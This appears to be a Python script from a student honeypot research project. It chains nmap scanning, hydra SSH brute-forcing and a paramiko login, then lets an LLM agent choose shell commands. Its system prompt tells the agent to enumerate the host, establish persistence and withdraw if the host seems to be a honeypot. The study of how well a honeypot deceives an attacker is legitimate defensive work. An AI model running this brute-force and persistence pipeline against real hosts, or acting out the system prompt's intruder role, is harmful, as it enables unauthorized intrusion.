#!/usr/bin/env python3
"""
Capstone Phase 2 - DECEPTION-AWARE AI attacker.
Phases 1-3 are IDENTICAL to attack.py / attack_ai.py (nmap -> hydra -> paramiko login),
so comparisons stay fair. Phase 4 differs: at every step the language model must FIRST
judge whether the host is a honeypot/decoy (a suspicion score 0.0-1.0 with the signals it
saw), and MAY ABORT if it becomes confident it is in a trap, exactly as a cautious real
intruder would. This lets us test whether the AI (LLM) honeypot's believability actually
holds up against an adversary that evaluates its target - the main open question from Phase 1.

Outputs the same ground-truth log format, plus ai_decisions.jsonl enriched with
`honeypot_suspicion` and `abort` per step (read by analyze.py).

AUTHORIZED USE ONLY: isolated lab honeypot on a host-only network. Attack traffic stays
on the isolated segment; only the LLM API call egresses. The agent is restricted to the
lab target below and never leaves the lab IP range.
"""
import subprocess, time, json, sys, os, re
from datetime import datetime, timezone
import paramiko
from openai import OpenAI

# ---------- CONFIG ----------
TARGET = os.environ.get("VICTIM_IP", "172.20.10.5")
PORT     = int(os.environ.get("HONEYPOT_PORT", "2222"))
USERLIST = "users.txt"
PASSLIST = "pass.txt"
GT_LOG   = "ground_truth.log"
GT_JSON  = "ground_truth.jsonl"
AI_LOG   = "ai_decisions.jsonl"
MODEL = "llama3.2:3b"     # swap to openai/gpt-oss-20b if this errors
MAX_CMDS = 14                        # safety cap on the loop
ABORT_THRESHOLD = 0.80              # if model's suspicion >= this AND it chooses abort, stop
# ----------------------------

session_id = datetime.now().strftime("%Y%m%d_%H%M%S")
OLLAMA_IP   = os.environ.get("OLLAMA_IP", "172.20.10.4")
OLLAMA_PORT = os.environ.get("OLLAMA_PORT", "11434")
client = OpenAI(base_url=f"http://{OLLAMA_IP}:{OLLAMA_PORT}/v1",
                api_key="ollama")

def log(phase, stage, action, detail=""):
    ts = datetime.now(timezone.utc).isoformat()
    line = f"{ts} | phase={phase} | stage={stage} | {action} | {detail}"
    print(line)
    with open(GT_LOG, "a") as f:
        f.write(line + "\n")
    with open(GT_JSON, "a") as f:
        f.write(json.dumps({"ts": ts, "session": session_id, "phase": phase,
                            "stage": stage, "action": action, "detail": detail,
                            "target": TARGET}) + "\n")

def ai_log(rec):
    rec = {"ts": datetime.now(timezone.utc).isoformat(), "session": session_id, **rec}
    with open(AI_LOG, "a") as f:
        f.write(json.dumps(rec) + "\n")

# ---------- phases 1-3 (identical to attack.py) ----------
def phase1_recon():
    log("recon", 1, "ATTACK_START", f"target={TARGET} mode=AI_v2_deception_aware")
    log("recon", 1, "nmap_scan_start", f"port {PORT}")
    try:
        out = subprocess.run(["nmap", "-sV", "-p", str(PORT), TARGET],
                             capture_output=True, text=True, timeout=120).stdout
        found = f"{PORT}/tcp" in out and "open" in out
        log("recon", 1, "nmap_scan_done", f"ssh_open={found}")
    except Exception as e:
        log("recon", 1, "nmap_error", str(e))

def phase2_bruteforce():
    log("login", 2, "hydra_start", f"{USERLIST} x {PASSLIST}")
    creds = None
    try:
        out = subprocess.run(["hydra", "-L", USERLIST, "-P", PASSLIST,
                              "-s", str(PORT), f"ssh://{TARGET}", "-t", "4", "-f"],
                             capture_output=True, text=True, timeout=300).stdout
        for ln in out.splitlines():
            if "login:" in ln and "password:" in ln:
                parts = ln.split()
                u = parts[parts.index("login:") + 1]
                p = parts[parts.index("password:") + 1]
                creds = (u, p)
                log("login", 2, "hydra_success", f"{u}/{p}")
                break
        if not creds:
            log("login", 2, "hydra_no_creds", "falling back to root/root")
            creds = ("root", "root")
    except Exception as e:
        log("login", 2, "hydra_error", str(e))
        creds = ("root", "root")
    return creds

def ssh_connect(user, pwd):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(TARGET, port=PORT, username=user, password=pwd,
              look_for_keys=False, allow_agent=False, timeout=30)
    return c

def phase3_login(creds):
    u, p = creds
    log("login", 2, "ssh_login_attempt", f"{u}/{p}")
    try:
        c = ssh_connect(u, p)
        log("login", 2, "ssh_login_success", f"{u}/{p}")
        return c
    except Exception as e:
        log("login", 2, "ssh_login_failed", str(e))
        return None

# ---------- interactive shell helpers ----------
def shell_read(chan, settle=1.2, max_bytes=65535):
    time.sleep(settle)
    out = ""
    while chan.recv_ready():
        out += chan.recv(max_bytes).decode(errors="ignore")
        time.sleep(0.3)
    return out

def shell_exec(chan, cmd):
    t0 = time.time()
    chan.send(cmd + "\n")
    out = shell_read(chan)
    return out, round(time.time() - t0, 2)   # also return latency: a honeypot "tell"

# ---------- phase 4: deception-aware AI loop ----------
SYSTEM_PROMPT = (
    "You are an automated penetration-testing agent in an AUTHORIZED, fully isolated lab, "
    "logged into a single SSH host. You are CAUTIOUS and deception-aware: skilled intruders "
    "know that defenders deploy honeypots (decoy systems that record everything), and getting "
    "caught in one is a failure. So at EVERY step you must first judge whether this host is a "
    "honeypot or a real system, using the evidence so far: implausibly easy access, canned or "
    "inconsistent command output, a filesystem or process table that doesn't hang together, "
    "missing or fake binaries, odd response latency, or known decoy artifacts. You may spend a "
    "step running a probe command to test realism (e.g. inspect /proc, environment, package "
    "state, command consistency) before committing. Your objective, IF this looks like a real "
    "host, is to enumerate it and then establish persistence, as a real intruder would, so the "
    "defender's detection can be tested. If you become confident (suspicion >= 0.8) that it is a "
    "honeypot, ABORT rather than continue, because a real attacker would withdraw. Never run "
    "anything destructive. "
    "Respond with ONLY a compact JSON object and nothing else, of the form: "
    '{"honeypot_suspicion": 0.0, "signals": "<what makes you (dis)trust it>", '
    '"command": "<one shell command, or empty if aborting/done>", "reason": "<short why>", '
    '"abort": false, "done": false}. '
    'Set "abort": true to withdraw from a suspected honeypot; set "done": true when the '
    "objective is complete on a host you judged real."
)

PERSIST_MARKERS = ("crontab", "authorized_keys", "rc.local", "/root/.ssh",
                   "systemctl", "/etc/cron", "/etc/init")

def extract_json(text):
    m = re.search(r"\{.*\}", text, re.DOTALL)
    if not m:
        return None
    try:
        return json.loads(m.group(0))
    except Exception:
        return None

def _clamp01(x):
    try:
        return max(0.0, min(1.0, float(x)))
    except Exception:
        return None

def _as_text(x):
    if isinstance(x, list):
        return "; ".join(str(i) for i in x)
    return str(x) if x is not None else ""


def phase4_ai_loop(c):
    chan = c.invoke_shell()
    banner = shell_read(chan, settle=1.5)
    messages = [
        {"role": "system", "content": SYSTEM_PROMPT},
        {"role": "user", "content":
            f"You are at an interactive shell. Initial prompt/banner:\n{banner[:1500]}\n"
            "First assess whether this is a honeypot, then choose your first action."},
    ]
    reached_stage = 2   # logged in
    for step in range(1, MAX_CMDS + 1):
        try:
            resp = client.chat.completions.create(
                model=MODEL, messages=messages, temperature=0.2,
                max_tokens=500)
            raw = resp.choices[0].message.content or ""
        except Exception as e:
            log("ai_command", reached_stage, "ai_api_error", str(e))
            break
        choice = extract_json(raw)
        if not choice:
            log("ai_command", reached_stage, "ai_parse_error", raw[:120])
            messages.append({"role": "user",
                             "content": "Invalid format. Reply with ONLY the JSON object."})
            continue
        susp   = _clamp01(choice.get("honeypot_suspicion"))
        signals = _as_text(choice.get("signals")).strip()
        cmd    = (choice.get("command") or "").strip()
        reason = _as_text(choice.get("reason")).strip()
        abort  = bool(choice.get("abort"))
        done   = bool(choice.get("done"))

        ai_log({"step": step, "honeypot_suspicion": susp, "signals": signals[:300],
                "command": cmd, "reason": reason[:200], "abort": abort, "done": done,
                "raw": raw[:500]})
        log("ai_assess", reached_stage, "ai_suspicion",
            f"susp={susp} :: {signals[:120]}")

        # withdraw from a suspected honeypot
        if abort or (susp is not None and susp >= ABORT_THRESHOLD and not cmd):
            log("ai_abort", reached_stage, "ai_aborted_honeypot",
                f"suspicion={susp} reason={reason[:120]}")
            break
        if done or not cmd:
            log("ai_command", reached_stage, "ai_done", reason[:120])
            break

        stage = 4 if any(m in cmd for m in PERSIST_MARKERS) else 3
        reached_stage = max(reached_stage, stage)
        phase = "persistence" if stage == 4 else "command_exec"
        log(phase, stage, "ai_cmd_run", cmd)
        log(phase, stage, "ai_cmd_reason", reason[:160])
        try:
            output, latency = shell_exec(chan, cmd)
        except Exception as e:
            output, latency = f"[exec error: {e}]", 0.0
            log(phase, stage, "ai_cmd_error", f"{cmd} :: {e}")
        messages.append({"role": "assistant", "content": raw})
        messages.append({"role": "user",
                         "content": f"Output of `{cmd}` (latency {latency}s):\n{output[:1500]}\n"
                                     "Re-assess honeypot suspicion, then choose the next action."})
        time.sleep(0.5)
    return chan

def main():
    cond = sys.argv[1] if len(sys.argv) > 1 else "C2"
    log("meta", 0, "CONDITION", f"{cond} (deception-aware AI attacker, model={MODEL})")
    phase1_recon()
    creds = phase2_bruteforce()
    c = phase3_login(creds)
    if c:
        phase4_ai_loop(c)
        c.close()
        log("meta", 0, "ATTACK_END", "session_closed")
    else:
        log("meta", 0, "ATTACK_END", "no_shell_access")

if __name__ == "__main__":
    main()
